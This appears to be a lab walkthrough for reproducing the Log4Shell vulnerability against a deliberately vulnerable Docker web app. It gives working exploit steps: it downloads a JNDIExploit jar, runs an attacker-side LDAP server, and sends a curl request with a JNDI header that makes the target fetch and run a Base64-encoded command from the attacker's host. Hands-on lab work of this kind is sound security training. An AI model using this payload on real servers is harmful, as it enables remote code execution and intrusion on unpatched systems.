## Documentation 
### Install Docker
```
sudo apt install docker
sudo apt install docker-compose
```

### Install git
```
sudo apt install git
```

### Clone the repo for the log4j website sample
```
git clone https://github.com/christophetd/log4shell-vulnerable-app
```

### Setup the log4j website
```
cd log4shell-vulnerable-app
sudo docker run --name vulnerable-app --rm -p 8080:8080 ghcr.io/christophetd/log4shell-vulnerable-app
```
You should now be able to connect to this webpage from your kali box with this address `http://address_of_machine:8080/`

This will print an error message. That is because there is currently nothing running through it.

SSH into the Kali box and build the docker file:
```
docker build . -t vulnerable-app
docker run -p 8080:8080 --name vulnerable-app --rm vulnerable-app
```

### Exploitation Steps

On your Kali machine, download the exploit, unzip it, and run it
```
wget https://github.com/black9/Log4shell_JNDIExploit/raw/main/JNDIExploit.v1.2.zip
unzip JNDIExploit.v1.2.zip
java -jar JNDIExploit-1.2-SNAPSHOT.jar -i your-private-ip -p 8888
```

You can now trigger the exploit by running this following command:

`curl 127.0.0.1:8080 -H 'X-Api-Version: ${jndi:ldap://your-private-ip:1389/Basic/Command/Base64/dG91Y2ggL3RtcC9wd25lZAo=}'`

You can put in any command you want after the "Base64" part of the URL. You just need to make sure it is encoded in Base64.

## Worked Cited
https://github.com/christophetd/log4shell-vulnerable-app